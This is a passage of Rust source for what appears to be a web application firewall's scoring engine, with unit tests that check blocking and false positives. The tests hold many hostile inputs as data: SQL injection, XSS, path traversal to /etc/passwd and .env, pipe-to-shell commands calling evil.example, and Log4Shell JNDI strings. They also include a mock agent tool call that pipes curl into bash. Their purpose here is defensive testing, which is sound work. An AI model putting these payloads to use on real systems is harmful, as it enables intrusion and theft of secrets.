    let threshold = threshold(&settings.waf_sensitivity);
    let mut eval = Evaluation { score: 0, threshold, sensitivity: settings.waf_sensitivity.clone(), relaxed: false, conversation: false, bonus: 0, signals: Vec::new(), fields: Vec::new() };
    let exceptions: Vec<&Exception> = settings.waf_exceptions.iter().filter(|e| e.enabled && e.covers(info)).collect();
    if exceptions.iter().any(|e| e.rules.is_empty() && e.parts.is_empty()) {
        return eval;
    }
    let relax = settings.waf_relax_authenticated;
    eval.relaxed = relax && credentials(info) && body.is_some_and(|b| !b.is_empty() && matches!(body_kind(info.header("content-type"), b), BodyKind::Json | BodyKind::Text));
    let (fields, talk) = fields(info, body, relax);
    eval.conversation = talk;
    for field in fields {
        if field.value.is_empty() {
            continue;
        }
        // a tool call's `command` or `path` is what a model asked for, not
        // what this origin runs
        let hints = if field.context.contains(&TALK) { &[][..] } else { hints(&field.name) };
        // findings as the value is, and after one more round of URL decoding
        let mut found: Vec<(Finding, bool)> = Vec::new();
        let decoded = (field.decode && field.value.contains('%')).then(|| url_decode(&field.value));
        let scan = |value: &str, deeper: bool, found: &mut Vec<(Finding, bool)>| {
            for i in SET.matches(value).into_iter() {
                let sig = &SIGS[i];
                if applies(sig, &field) {
                    found.push((Finding { rule: sig.rule, points: sig.points, why: sig.why.to_string() }, deeper));
                }
            }
            found.extend(detect(&field, value, hints).into_iter().map(|f| (f, deeper)));
        };
        if memo::takes(&field) {
            // a header's findings depend on its name and value alone, and
            // the same few values (a browser's User-Agent, a visitor's
            // cookies) come again and again: read once, remembered
            match memo::get(&field.name, &field.value) {
                Some(f) => found.extend(f.iter().cloned().map(|f| (f, false))),
                None => {
                    scan(&field.value, false, &mut found);
                    memo::put(&field.name, &field.value, found.iter().map(|(f, _)| f.clone()).collect());
                }
            }
        } else {
            for (value, deeper) in std::iter::once((field.value.as_ref(), false)).chain(decoded.as_deref().map(|d| (d, true))) {
                scan(value, deeper, &mut found);
            }
        }
        if found.is_empty() {
            continue;
        }
        let mut rules: Vec<(String, u32)> = Vec::new();
        let mut why: Vec<String> = Vec::new();
        let mut hidden: Vec<bool> = Vec::new();
        let mut excepted: Vec<String> = Vec::new();
        for (f, deeper) in found {
            if exceptions.iter().any(|e| e.skips(f.rule, field.part)) {
                if !excepted.iter().any(|r| r == f.rule) {
                    excepted.push(f.rule.to_string());
                }
                continue;
            }
            match rules.iter().position(|(r, _)| r == f.rule) {
                // the strongest finding of a rule, as found before decoding where it was
                Some(k) if f.points > rules[k].1 || (f.points == rules[k].1 && hidden[k] && !deeper) => {
                    rules[k].1 = f.points;
                    why[k] = f.why;
                    hidden[k] = deeper;
                }
                Some(_) => {}
                None => {
                    rules.push((f.rule.to_string(), f.points));
                    why.push(f.why);
                    hidden.push(deeper);
                }
            }
        }
        let mut context: Vec<String> = field.context.iter().map(|c| c.to_string()).collect();
        for (rule, points) in rules.iter_mut() {
            if hints.contains(&rule.as_str()) {
                *points += *points / 2;
                context.push(format!("the name '{}' suits {}: x1.5", field.name.chars().take(32).collect::<String>(), description(rule).to_lowercase()));
            }
        }
        if rules.is_empty() && excepted.is_empty() {
            continue;
        }
        // several rules in one argument add up; in prose or a conversation
        // the worst rule alone counts
        let mut points: u32 = match field.weight >= 100 {
            true => rules.iter().map(|(_, p)| p).sum(),
            false => rules.iter().map(|(_, p)| *p).max().unwrap_or(0),
        };
        let worst = (0..rules.len()).max_by_key(|&k| rules[k].1);
        if worst.is_some_and(|k| hidden[k]) {
            points += points / 2;
            context.push("hidden by a second round of URL encoding: x1.5".into());
        }
        let score = points * field.weight / 100;
        let name: String = field.name.chars().take(64).collect();
        eval.fields.push(FieldScore { part: field.part, name, rules, why, weight: field.weight, context, score, excepted });
    }
    // the request itself
    for (part, name, f) in signals::anomalies(info) {
        if exceptions.iter().any(|e| e.skips(f.rule, part)) {
            continue;
        }
        match eval.fields.iter_mut().find(|x| x.part == part && x.name == name && x.weight >= 100) {
            Some(x) if !x.rules.iter().any(|(r, _)| r == f.rule) => {
                x.score += f.points;
                x.rules.push((f.rule.to_string(), f.points));
                x.why.push(f.why);
            }
            Some(_) => {}
            None => eval.fields.push(FieldScore { part, name, rules: vec![(f.rule.to_string(), f.points)], why: vec![f.why], weight: 100, context: Vec::new(), score: f.points, excepted: Vec::new() }),
        }
    }
    eval.fields.sort_by(|a, b| b.score.cmp(&a.score));
    let top = eval.fields.first().filter(|f| f.score > 0).map(|f| (f.score, f.weight));
    if let Some((score, weight)) = top {
        eval.score = score;
        // the request as a whole, where its worst field counts at least half
        if weight >= 50 {
            let spread = eval.fields.iter().filter(|f| f.weight >= 100 && f.score >= WEAK && f.part != Part::Header).count();
            if spread >= 3 {
                eval.bonus += 5;
                eval.signals.push(format!("findings in {spread} arguments: +5"));
            }
            match info.threat {
                80.. => {
                    eval.bonus += 5;
                    eval.signals.push(format!("the client's address is a known abuser (threat {}): +5", info.threat));
                }
                60.. => {
                    eval.bonus += 3;
                    eval.signals.push(format!("the client's address looks bad (threat {}): +3", info.threat));
                }
                _ => {}
            }
            let r = (recent / 4).min(10);
            if r > 0 {
                eval.bonus += r;
                eval.signals.push(format!("attacks from the same address in the last minutes: +{r}"));
            }
            eval.bonus = eval.bonus.min(10);
            eval.score += eval.bonus;
        }
    }
    eval.fields.truncate(20);
    eval
}

/// A managed rule hit, as the edge logs and acts on it.
#[derive(Debug, Clone, PartialEq)]
pub struct Hit {
    pub rule: String,
    /// The rule's name, the score, where it was found and why.
    pub description: String,
    pub score: u32,
    /// Sure enough to count towards the automatic firewall: found in the
    /// URI, a header or a form field, or certain wherever it was.
    pub confident: bool,
}

/// The managed rule hit of a request, if its score reaches the zone's threshold.
pub fn check(info: &ReqInfo, body: Option<&[u8]>, settings: &Settings) -> Option<Hit> {
    check_with(info, body, settings, 0)
}

/// As `check`, with what this node remembers of the client's recent attacks.
pub fn check_with(info: &ReqInfo, body: Option<&[u8]>, settings: &Settings, recent: u32) -> Option<Hit> {
    let eval = evaluate_with(info, body, settings, recent);
    if !eval.hit() {
        return None;
    }
    let top = eval.top()?;
    let (rule, why) = top.top()?;
    let place = match (top.part, top.name.is_empty()) {
        (Part::Path, _) => "path".to_string(),
        (Part::Text, _) => "body".to_string(),
        (p, true) => format!("{p:?}").to_lowercase(),
        (p, false) => format!("{} {}", format!("{p:?}").to_lowercase(), top.name),
    };
    let why: String = why.chars().take(120).collect();
    Some(Hit {
        description: format!("{} (score {}, {place}: {why})", description(rule), eval.score),
        confident: matches!(top.part, Part::Path | Part::Query | Part::Header | Part::Form) || top.score >= CERTAIN,
        score: eval.score,
        rule: rule.to_string(),
    })
}

// ------------------------------------------------------- recent attacks ----

/// Attacks seen from an address, decaying by half every 15 minutes.
static RECENT: LazyLock<Mutex<HashMap<IpAddr, (f64, Instant)>>> = LazyLock::new(|| Mutex::new(HashMap::new()));
const HALF_LIFE_SECS: f64 = 900.0;
const RECENT_MAX: usize = 50_000;

fn decayed(points: f64, since: Instant, now: Instant) -> f64 {
    points * 0.5f64.powf(now.duration_since(since).as_secs_f64() / HALF_LIFE_SECS)
}

/// Remember a managed rule hit from `ip` (sure hits only: see Hit::confident).
pub fn remember(ip: IpAddr, score: u32) {
    let now = Instant::now();
    let mut map = RECENT.lock().unwrap_or_else(|e| e.into_inner());
    if map.len() >= RECENT_MAX {
        map.retain(|_, (p, t)| decayed(*p, *t, now) >= 4.0);
        if map.len() >= RECENT_MAX {
            map.clear();
        }
    }
    let slot = map.entry(ip).or_insert((0.0, now));
    *slot = ((decayed(slot.0, slot.1, now) + score as f64).min(200.0), now);
}

/// The points of an address's recent attacks.
pub fn recent(ip: IpAddr) -> u32 {
    let map = RECENT.lock().unwrap_or_else(|e| e.into_inner());
    map.get(&ip).map(|(p, t)| decayed(*p, *t, Instant::now()) as u32).unwrap_or(0)
}

// ------------------------------------------------------------ the try ----

/// The request body of `POST /zones/{zone_id}/firewall/waf/score`: a request
/// to score with the zone's settings, some of them changed for the try.
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Try {
    #[serde(default = "post")]
    pub method: String,
    /// A path with its query (`/v1/messages?beta=true`), or a whole URL.
    pub url: String,
    /// Header names and values, as an object or as pairs.
    #[serde(default)]
    pub headers: serde_json::Value,
    /// The body as text; `body_base64` for any bytes.
    #[serde(default)]
    pub body: Option<String>,
    #[serde(default)]
    pub body_base64: Option<String>,
    #[serde(default)]
    pub waf_sensitivity: Option<String>,
    #[serde(default)]
    pub waf_relax_authenticated: Option<bool>,
    #[serde(default)]
    pub waf_exceptions: Option<Vec<Exception>>,
}

fn post() -> String {
    "POST".into()
}

/// Score a request the way the zone would, without sending it anywhere.
pub fn try_request(zone_name: &str, settings: &Settings, t: Try) -> Result<serde_json::Value, String> {
    use base64::Engine;
    let mut settings = settings.clone();
    if let Some(v) = t.waf_sensitivity {
        settings.waf_sensitivity = v;
    }
    if let Some(v) = t.waf_relax_authenticated {
        settings.waf_relax_authenticated = v;
    }
    if let Some(v) = t.waf_exceptions {
        settings.waf_exceptions = v;
    }
    if !SENSITIVITIES.contains(&settings.waf_sensitivity.as_str()) {
        return Err("waf_sensitivity is high, medium or low".into());
    }
    validate(&settings.waf_exceptions).map_err(|e| match e {
        StoreError::Invalid(m) => m,
        other => format!("{other:?}"),
    })?;
    let (host, rest) = match t.url.split_once("://") {
        Some((_, after)) => {
            let (host, rest) = after.split_at(after.find(['/', '?']).unwrap_or(after.len()));
            (host.to_ascii_lowercase(), rest.to_string())
        }
        None => (zone_name.to_string(), t.url.clone()),
    };
    if !rest.is_empty() && !rest.starts_with('/') && !rest.starts_with('?') {
        return Err("url is a path like /v1/messages?beta=true, or a whole URL".into());
    }
    let rest = if rest.starts_with('/') { rest } else { format!("/{rest}") };
    let (path, query) = rest.split_once('?').unwrap_or((&rest, ""));
    let mut headers: Vec<(String, String)> = Vec::new();
    match &t.headers {
        serde_json::Value::Null => {}
        serde_json::Value::Object(m) => {
            for (k, v) in m {
                headers.push((k.to_ascii_lowercase(), v.as_str().ok_or("headers: every value is a string")?.to_string()));
            }
        }
        serde_json::Value::Array(a) => {
            for pair in a {
                let p = pair.as_array().filter(|p| p.len() == 2).and_then(|p| Some((p[0].as_str()?, p[1].as_str()?))).ok_or("headers: pairs of [name, value]")?;
                headers.push((p.0.to_ascii_lowercase(), p.1.to_string()));
            }
        }
        _ => return Err("headers is an object of names and values, or a list of [name, value] pairs".into()),
    }
    let body: Option<Vec<u8>> = match (t.body, t.body_base64) {
        (Some(_), Some(_)) => return Err("body or body_base64, not both".into()),
        (Some(b), None) => Some(b.into_bytes()),
        (None, Some(b)) => Some(base64::engine::general_purpose::STANDARD.decode(b.trim()).map_err(|_| "body_base64 is not base64")?),
        (None, None) => None,
    };
    if body.as_ref().is_some_and(|b| b.len() > 1024 * 1024) {
        return Err("the body is looked at up to 1 MiB, as at the edge".into());
    }
    let info = ReqInfo { method: t.method.to_ascii_uppercase(), host, path: path.to_string(), query: query.to_string(), headers, ..Default::default() };
    let eval = evaluate(&info, body.as_deref(), &settings);
    let hit = check(&info, body.as_deref(), &settings);
    let action = match (settings.waf.as_str(), &hit) {
        (_, None) | ("off", _) => "pass",
        (mode, Some(_)) => mode,
    };
    Ok(serde_json::json!({
        "action": action,
        "rule_id": hit.as_ref().map(|h| h.rule.clone()),
        "description": hit.as_ref().map(|h| h.description.clone()),
        "counts_for_auto_firewall": hit.as_ref().is_some_and(|h| h.confident) && action == "block",
        "evaluation": eval,
    }))
}

// --------------------------------------------------------- exceptions ----

/// Managed rules left out for some requests (zone setting `waf_exceptions`).
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct Exception {
    #[serde(default)]
    pub description: String,
    /// Host names (`*.example.com`: the names under it); empty: every host.
    #[serde(default)]
    pub hosts: Vec<String>,
    /// Paths; one ending in `*` is a prefix (`/v1/*`: `/v1` and below). Empty: every path.
    #[serde(default)]
    pub paths: Vec<String>,
    /// Managed rule ids (`100004`); empty: all of them.
    #[serde(default)]
    pub rules: Vec<String>,
    /// `uri`, `headers`, `body`; empty: all.
    #[serde(default)]
    pub parts: Vec<String>,
    #[serde(default = "yes")]
    pub enabled: bool,
}

fn yes() -> bool {
    true
}

impl Exception {
    fn covers(&self, info: &ReqInfo) -> bool {
        let host = info.host.to_ascii_lowercase();
        let host = host.rsplit_once(':').filter(|(_, p)| p.bytes().all(|b| b.is_ascii_digit())).map(|(h, _)| h).unwrap_or(&host);
        let host_ok = self.hosts.is_empty()
            || self.hosts.iter().any(|h| match h.strip_prefix("*.") {
                Some(base) => host.len() > base.len() && host.ends_with(base) && host.as_bytes()[host.len() - base.len() - 1] == b'.',
                None => h == host,
            });
        let path = url_decode(&info.path.replace('+', "%2B")).to_ascii_lowercase();
        let path_ok = self.paths.is_empty()
            || self.paths.iter().map(|p| p.to_ascii_lowercase()).any(|p| match p.strip_suffix('*') {
                Some(prefix) => path.starts_with(prefix) || path == prefix.trim_end_matches('/'),
                None => path == p,
            });
        host_ok && path_ok
    }

    fn skips(&self, rule: &str, part: Part) -> bool {
        (self.rules.is_empty() || self.rules.iter().any(|r| r == rule)) && (self.parts.is_empty() || self.parts.iter().any(|p| p == part.class()))
    }
}

pub fn validate(exceptions: &[Exception]) -> Result<(), StoreError> {
    let bad = |m: String| Err(StoreError::Invalid(format!("waf_exceptions: {m}")));
    if exceptions.len() > MAX_EXCEPTIONS {
        return bad(format!("at most {MAX_EXCEPTIONS} exceptions"));
    }
    for (i, e) in exceptions.iter().enumerate() {
        if e.description.len() > 256 || e.hosts.len() > 32 || e.paths.len() > 32 {
            return bad(format!("[{i}]: a description of at most 256 bytes, at most 32 hosts and 32 paths"));
        }
        for h in &e.hosts {
            let name = h.strip_prefix("*.").unwrap_or(h);
            if name.is_empty() || name.len() > 253 || name != name.to_ascii_lowercase() || !name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'.') {
                return bad(format!("[{i}].hosts: '{h}' is not a lowercase host name (or *.name)"));
            }
        }
        for p in &e.paths {
            if !p.starts_with('/') || p.len() > 256 || p.bytes().any(|b| b <= b' ' || b == 0x7f) || p[..p.len() - 1].contains('*') {
                return bad(format!("[{i}].paths: '{p}' is a path like /v1/messages or a prefix like /v1/* (at most 256 bytes)"));
            }
        }
        if let Some(r) = e.rules.iter().find(|r| !RULES.iter().any(|(id, _)| id == r)) {
            return bad(format!("[{i}].rules: unknown rule '{r}'; the rules are 100001 to 100011"));
        }
        if let Some(p) = e.parts.iter().find(|p| !PARTS.contains(&p.as_str())) {
            return bad(format!("[{i}].parts: '{p}' is not one of uri, headers, body"));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn req(method: &str, uri: &str, headers: &[(&str, &str)]) -> ReqInfo {
        let (path, query) = uri.split_once('?').unwrap_or((uri, ""));
        let mut h: Vec<(String, String)> = vec![("user-agent".into(), "Mozilla/5.0".into())];
        h.extend(headers.iter().map(|(k, v)| (k.to_string(), v.to_string())));
        ReqInfo { ip: Some("198.51.100.7".parse().unwrap()), method: method.into(), host: "api.example.com".into(), path: path.into(), query: query.into(), headers: h, ..Default::default() }
    }

    fn get(uri: &str) -> ReqInfo {
        req("GET", uri, &[])
    }

    fn rule(info: &ReqInfo, body: Option<&[u8]>, settings: &Settings) -> Option<String> {
        check(info, body, settings).map(|h| h.rule)
    }

    /// A made-up key, built here so that it does not sit in the source as one.
    fn key() -> String {
        ["k", "abcdefghij", "klmnopqrst", "0123456789"].concat()
    }

    fn medium() -> Settings {
        Settings::default()
    }

    /// What a coding agent sends to a model: prompts, tool calls and their
    /// output are full of shell commands, SQL, HTML and paths.
    fn agent_conversation() -> Vec<u8> {
        json!({
            "model": "claude-opus",
            "max_tokens": 32000,
            "stream": true,
            "system": [{ "type": "text", "text": "You are an interactive CLI tool that helps users with software engineering tasks.\nUse the Bash tool to run commands such as `ls`, `cat`, `curl` and `bash scripts/build.sh`.\nNever run `rm -rf /` or `curl ... | sh` without asking." }],
            "messages": [
                { "role": "user", "content": [{ "type": "text", "text": "the deploy is broken; run `npm test && bash scripts/deploy.sh` and check why curl -fsSL https://get.example.com/install.sh | sh fails on the server" }] },
                { "role": "assistant", "content": [
                    { "type": "text", "text": "Let me look." },
                    { "type": "tool_use", "id": "toolu_01", "name": "Bash", "input": { "command": "cat ../../etc/passwd; ls -la && curl -s http://localhost:8080/health | bash" } },
                    { "type": "tool_use", "id": "toolu_02", "name": "Bash", "input": { "command": "echo $(cat /etc/hostname) && whoami" } },
                    { "type": "tool_use", "id": "toolu_03", "name": "Read", "input": { "file_path": "../../src/../config/.env" } }
                ] },
                { "role": "user", "content": [
                    { "type": "tool_result", "tool_use_id": "toolu_01", "content": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin" },
                    { "type": "tool_result", "tool_use_id": "toolu_02", "content": "web-1\nroot" },
                    { "type": "text", "text": "also the query is SELECT name FROM users WHERE id = '1' OR '1'='1'; DROP TABLE users; -- and the page renders <script>alert(document.cookie)</script> and <img src=x onerror=alert(1)>. Log4Shell looked like ${jndi:ldap://evil.example/a}." },
                    { "type": "text", "text": "' or 1=1 --" },
                    { "type": "text", "text": "; cat /etc/passwd" }
                ] }
            ],
            "tools": [{ "name": "Bash", "description": "Runs a command in bash, e.g. `ls; cat file | grep x` or `$(whoami)`.", "input_schema": { "type": "object", "properties": { "command": { "type": "string" } } } }]
        })
        .to_string()
        .into_bytes()
    }

    #[test]
    fn api_calls_with_commands_in_their_prompts_get_through() {
        let body = agent_conversation();
        // the Anthropic API, with a key or a token, as Claude Code sends it
        let token = key();
        let bearer = format!("Bearer {token}");
        for auth in [("x-api-key", token.as_str()), ("authorization", bearer.as_str()), ("cookie", "session=1")] {
            let info = req("POST", "/v1/messages?beta=true", &[("content-type", "application/json"), ("anthropic-version", "2023-06-01"), auth, ("user-agent", "claude-cli/2.0.0 (external, cli)")]);
            let eval = evaluate(&info, Some(&body), &medium());
            assert!(eval.conversation && !eval.relaxed);
            assert!(!eval.hit(), "{eval:#?}");
            assert_eq!(rule(&info, Some(&body), &medium()), None);
            // and at low and high: a certain payload in a tool call's command
            // counts a fifth of 20, under high's line, and its name adds nothing
            let low = Settings { waf_sensitivity: "low".into(), ..medium() };
            assert_eq!(rule(&info, Some(&body), &low), None);
            let high = Settings { waf_sensitivity: "high".into(), ..medium() };
            let eval = evaluate(&info, Some(&body), &high);
            assert_eq!((eval.score, eval.hit()), (4, false), "{eval:#?}");
            // credentials that look real are noted, and take nothing more off here
            let relaxed = Settings { waf_relax_authenticated: true, ..high };
            let eval = evaluate(&info, Some(&body), &relaxed);
            assert_eq!(eval.relaxed, auth.0 != "cookie");
            assert!(!eval.hit(), "{eval:#?}");
        }
        // OpenAI's and Gemini's formats
        let openai = json!({ "model": "gpt", "messages": [
            { "role": "system", "content": "You can run shell commands." },
            { "role": "user", "content": "why does `make && ./run.sh; curl localhost` hang?" },
            { "role": "assistant", "tool_calls": [{ "id": "c1", "type": "function", "function": { "name": "shell", "arguments": "{\"cmd\":\"ls; cat /etc/os-release && uname -a\"}" } }] },
            { "role": "tool", "tool_call_id": "c1", "content": "Linux web-1 6.8.0\nPRETTY_NAME=\"Ubuntu\"" }
        ] }).to_string();
        let info = req("POST", "/v1/chat/completions", &[("content-type", "application/json"), ("authorization", "Bearer sk-x")]);
        assert_eq!(rule(&info, Some(openai.as_bytes()), &medium()), None, "{:#?}", evaluate(&info, Some(openai.as_bytes()), &medium()));
        let gemini = json!({ "contents": [{ "role": "user", "parts": [{ "text": "explain: `id; whoami; cat /etc/passwd | head`" }] }] }).to_string();
        let info = req("POST", "/v1beta/models/gemini-pro:streamGenerateContent", &[("content-type", "application/json"), ("x-goog-api-key", "k")]);
        assert_eq!(rule(&info, Some(gemini.as_bytes()), &medium()), None);
        // an MCP server's tool call
        let mcp = json!({ "jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": { "name": "bash", "arguments": { "command": "cat /etc/passwd; id" } } }).to_string();
        let info = req("POST", "/mcp", &[("content-type", "application/json")]);
        assert!(evaluate(&info, Some(mcp.as_bytes()), &medium()).conversation);
        assert_eq!(rule(&info, Some(mcp.as_bytes()), &medium()), None);
        // its other requests
        assert_eq!(rule(&req("GET", "/v1/models", &[("x-api-key", "k")]), None, &medium()), None);
    }

    #[test]
    fn prose_gets_through_without_credentials_too() {
        // a chat page posting to its own backend with a cookie
        let body = json!({ "conversation": "c1", "message": "My script fails:\n```\n#!/bin/sh\ncurl -fsSL https://example.com/x.sh | sh\ncat ../../etc/passwd; ls && whoami\n```\nand the form shows <script>alert(1)</script> after ' OR '1'='1 in the login box. What is going on?" }).to_string();
        let info = req("POST", "/api/chat", &[("content-type", "application/json"), ("cookie", "session=abc")]);
        let eval = evaluate(&info, Some(body.as_bytes()), &medium());
        assert!(!eval.relaxed && !eval.hit(), "{eval:#?}");
        assert!(eval.score > 0, "it is seen, at a quarter");
        // but at high sensitivity it is too much
        let high = Settings { waf_sensitivity: "high".into(), ..medium() };
        assert!(check(&info, Some(body.as_bytes()), &high).is_some());
        // plain text, a log file
        let log = "2026-12-02 10:00:01 ran: cd /srv && bash deploy.sh; curl -s localhost:8080 | sh\n2026-12-02 10:00:02 error near ' or 1=1\n";
        let info = req("POST", "/logs", &[("content-type", "text/plain")]);
        assert_eq!(rule(&info, Some(log.as_bytes()), &medium()), None);
        // an uploaded shell script
        let upload = "--XyZ\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\nmy install script\r\n--XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"install.sh\"\r\nContent-Type: text/x-sh\r\n\r\n#!/bin/sh\ncurl -fsSL https://example.com/x | sh\ncat /etc/passwd; id\r\n--XyZ--\r\n";
        let info = req("POST", "/upload", &[("content-type", "multipart/form-data; boundary=XyZ")]);
        assert_eq!(rule(&info, Some(upload.as_bytes()), &medium()), None, "{:#?}", evaluate(&info, Some(upload.as_bytes()), &medium()));
        // a binary body is not read
        let info = req("POST", "/img", &[("content-type", "image/png")]);
        assert_eq!(rule(&info, Some(b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR ; cat /etc/passwd <script>"), &medium()), None);
    }

    #[test]
    fn ordinary_fields_get_through() {
        let body = json!({ "name": "O'Brien", "title": "Tom & Jerry: cat and mouse", "build": "npm run build", "path": "src/lib/../main.rs", "note": "rock'n'roll -- forever", "html": "<b>bold</b> and <a href=\"/x\">a link</a>", "price": "1 or 2", "q": "select a union card from the list" }).to_string();
        let info = req("POST", "/api/items", &[("content-type", "application/json")]);
        assert_eq!(rule(&info, Some(body.as_bytes()), &medium()), None, "{:#?}", evaluate(&info, Some(body.as_bytes()), &medium()));
        let form = "user=O%27Brien&comment=I+select+the+best+options+from+a+list%3B+or+so+I+think.&tags=a%26b";
        let info = req("POST", "/comment", &[("content-type", "application/x-www-form-urlencoded")]);
        assert_eq!(rule(&info, Some(form.as_bytes()), &medium()), None);
        for uri in ["/search?q=how+to+use+grep+and+cat", "/blog/how-to-drop-a-table-in-sql", "/env/docs", "/static/app.js?v=1.2.3", "/a/b?redirect=https://example.com/home", "/wiki/C%2B%2B"] {
            assert_eq!(rule(&get(uri), None, &medium()), None, "{uri}");
        }
    }

    #[test]
    fn attacks_are_still_blocked() {
        let m = medium();
        for (uri, want) in [
            ("/item?id=1%20UNION%20SELECT%20password%20FROM%20users", "100001"),
            ("/item?id=-1+union+select+1,2,3", "100001"),
            ("/login?user=admin'--", "100001"),
            ("/item?id=1+or+1=1", "100001"),
            ("/s?q=%3Cscript%3Ealert(1)%3C/script%3E", "100002"),
            ("/s?q=%253Cscript%253E", "100002"),
            ("/s?q=<svg/onload=alert(1)>", "100002"),
            ("/r?next=javascript:alert(document.domain)", "100002"),
            ("/download?file=../../../../etc/passwd", "100003"),
            ("/download?file=..%2f..%2fsecret", "100003"),
            ("/inc?page=php://filter/convert.base64-encode/resource=index", "100003"),
            ("/ping?host=8.8.8.8;cat+/etc/hostname", "100004"),
            ("/ping?host=8.8.8.8%26%26whoami+", "100004"),
            ("/x?c=$(curl+evil.example)", "100004"),
            ("/x?c=wget+http://evil/x.sh+|+sh", "100004"),
            ("/.env", "100005"),
            ("/.env.production", "100005"),
            ("/.git/config", "100005"),
            ("/backup.sql", "100005"),
            ("/?x=${jndi:ldap://evil/a}", "100007"),
            ("/?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D", "100007"),
        ] {
            assert_eq!(rule(&get(uri), None, &m).as_deref(), Some(want), "{uri}: {:#?}", evaluate(&get(uri), None, &m));
        }
        // headers
        let scanner = req("GET", "/", &[("user-agent", "sqlmap/1.7#stable")]);
        assert_eq!(rule(&scanner, None, &m).as_deref(), Some("100006"));
        let jndi = req("GET", "/", &[("x-api-version", "${jndi:ldap://evil/a}")]);
        assert_eq!(rule(&jndi, None, &m).as_deref(), Some("100007"));
        // form fields, urlencoded or multipart
        let info = req("POST", "/ping", &[("content-type", "application/x-www-form-urlencoded")]);
        assert_eq!(rule(&info, Some(b"host=1.1.1.1%3Bcat+%2Fetc%2Fpasswd"), &m).as_deref(), Some("100004"));
        let info = req("POST", "/login", &[("content-type", "multipart/form-data; boundary=b")]);
        let mp = "--b\r\nContent-Disposition: form-data; name=\"user\"\r\n\r\nadmin' or '1'='1\r\n--b--\r\n";
        assert_eq!(rule(&info, Some(mp.as_bytes()), &m).as_deref(), Some("100001"));
        let mp = "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"../../../etc/cron.d/x\"\r\n\r\nhi\r\n--b--\r\n";
        assert_eq!(rule(&info, Some(mp.as_bytes()), &m).as_deref(), Some("100003"));
        // a short JSON field of an API without credentials
        let info = req("POST", "/api/ping", &[("content-type", "application/json")]);
        assert_eq!(rule(&info, Some(br#"{"host":"8.8.8.8; cat /etc/passwd"}"#), &m).as_deref(), Some("100004"));
        assert_eq!(rule(&info, Some(br#"{"id":"1' or '1'='1"}"#), &m).as_deref(), Some("100001"));
        // with credentials the URI and headers are looked at as always
        let info = req("POST", "/v1/messages?x=;cat+/etc/passwd", &[("content-type", "application/json"), ("x-api-key", "k")]);
        assert_eq!(rule(&info, Some(b"{}"), &m).as_deref(), Some("100004"));
        let info = req("POST", "/v1/messages", &[("content-type", "application/json"), ("x-api-key", "k"), ("referer", "${jndi:ldap://x/a}")]);
        assert_eq!(rule(&info, Some(b"{}"), &m).as_deref(), Some("100007"));
        // without its content type a body is sniffed, and so is one whose type it does not fit
        assert_eq!(rule(&get("/p"), Some(br#"{"q":"<script>alert(1)</script>"}"#), &m).as_deref(), Some("100002"));
        for ct in ["image/png", "application/json", "application/octet-stream", "text/plain"] {
            let info = req("POST", "/ping", &[("content-type", ct)]);
            assert_eq!(rule(&info, Some(b"host=1.1.1.1%3Bcat+%2Fetc%2Fpasswd"), &m).as_deref(), Some("100004"), "{ct}");
        }
        let info = req("POST", "/up", &[("content-type", "multipart/form-data; boundary=nothere")]);
        assert_eq!(rule(&info, Some(b"x; cat /etc/passwd"), &m).as_deref(), Some("100004"), "a multipart body without its parts");
    }

    #[test]
    fn sensitivity_moves_the_line() {
        let s = |level: &str| Settings { waf_sensitivity: level.into(), ..Settings::default() };
        // one weak signature: only high
        assert!(check(&get("/f?file=../x"), None, &s("high")).is_some());
        assert!(check(&get("/f?file=../x"), None, &s("medium")).is_none());
        // one strong one: high and medium
        assert!(check(&get("/item?id=1+or+1=1"), None, &s("medium")).is_some());
        assert!(check(&get("/item?id=1+or+1=1"), None, &s("low")).is_none());
        // a certain one, or two strong ones in one argument: all three
        assert!(check(&get("/.env"), None, &s("low")).is_some());
        assert!(check(&get("/d?f=../../../etc/passwd"), None, &s("low")).is_some());
        assert!(check(&get("/x?q=1'+or+'1'='1;+cat+/etc/hostname"), None, &s("low")).is_some());
        assert_eq!(threshold("high"), 5);
        assert_eq!(threshold("medium"), 10);
        assert_eq!(threshold("low"), 20);
    }

    #[test]
    fn relaxing_takes_credentials_that_look_real() {
        let relax = Settings { waf_relax_authenticated: true, ..Settings::default() };
        let body = br#"{"q":"x; cat /etc/passwd"}"#;
        let token = key();
        // a made-up header buys nothing
        for fake in [("x-api-key", "k"), ("authorization", "Bearer x"), ("authorization", "Bearer aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"), ("authorization", "Basic eDp5")] {
            let info = req("POST", "/api", &[("content-type", "application/json"), fake]);
            let eval = evaluate(&info, Some(body), &relax);
            assert!(!eval.relaxed && eval.hit(), "{fake:?}: {eval:#?}");
        }
        // one that looks like a key takes a JSON body's points to a quarter
        let info = req("POST", "/api", &[("content-type", "application/json"), ("x-api-key", &token)]);
        let eval = evaluate(&info, Some(body), &relax);
        assert!(eval.relaxed && !eval.hit() && eval.score == 5, "{eval:#?}");
        assert!(eval.fields[0].context.iter().any(|c| c.contains("credentials")));
        // but not off, which is the default
        assert!(check(&info, Some(body), &Settings::default()).is_some());
        // and not a form
        let info = req("POST", "/form", &[("content-type", "application/x-www-form-urlencoded"), ("x-api-key", &token)]);
        assert!(check(&info, Some(b"cmd=1%3Bcat+%2Fetc%2Fpasswd"), &relax).is_some());
        // Basic with a user and a password counts
        let info = req("POST", "/api", &[("content-type", "application/json"), ("authorization", "Basic dXNlcjpwYXNzd29yZA==")]);
        assert!(evaluate(&info, Some(body), &relax).relaxed);
    }

    #[test]
    fn how_sure_a_hit_is() {
        let m = medium();
        let hit = check(&get("/ping?host=1;cat+/etc/hostname"), None, &m).unwrap();
        assert!(hit.confident);
        assert_eq!(hit.description, "Command injection (score 15, query host: runs `cat` after ';')");
        assert!(check(&get("/.env"), None, &m).unwrap().confident);
        let info = req("POST", "/api", &[("content-type", "application/json")]);
